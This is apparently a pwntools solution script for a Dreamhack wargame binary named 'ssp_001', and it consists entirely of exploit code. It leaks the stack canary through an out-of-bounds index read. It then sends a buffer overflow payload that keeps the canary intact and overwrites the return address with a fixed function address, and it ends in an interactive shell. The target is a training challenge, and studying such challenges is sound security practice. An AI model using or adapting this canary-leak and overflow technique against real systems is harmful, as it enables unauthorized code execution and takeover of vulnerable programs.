from pwn import *

exe = ELF('./ssp_001')
p = process(exe.path)
p = remote('host3.dreamhack.games', 21270)
"""
gdb.attach(p,gdbscript= '''
    b main 
    
    ''')
"""
canary= b'00'
for i in range(3):
    p.sendlineafter(b'> ',b'P')
    if i ==0:
        p.sendlineafter(b'index : ',b'129')
    elif i == 1:
        p.sendlineafter(b'index : ',b'130')
    elif i == 2:
        p.sendlineafter(b'index : ',b'131')
    p.recvuntil(b'is : ',)
    canary =  p.recv(2)+canary 
    print(canary)
canary= b'0x'+ canary 
canary= int(canary,16)
log.info("Canary Leak: " + hex(canary))

p.sendlineafter(b'> ',b'E')
p.sendlineafter(b'Name Size : ',b'128')
payload = b'A'*64
payload += p32(canary)
payload += b'A'*8
payload += p32(0x080486b9)
p.sendlineafter(b'Name : ',payload)
p.interactive()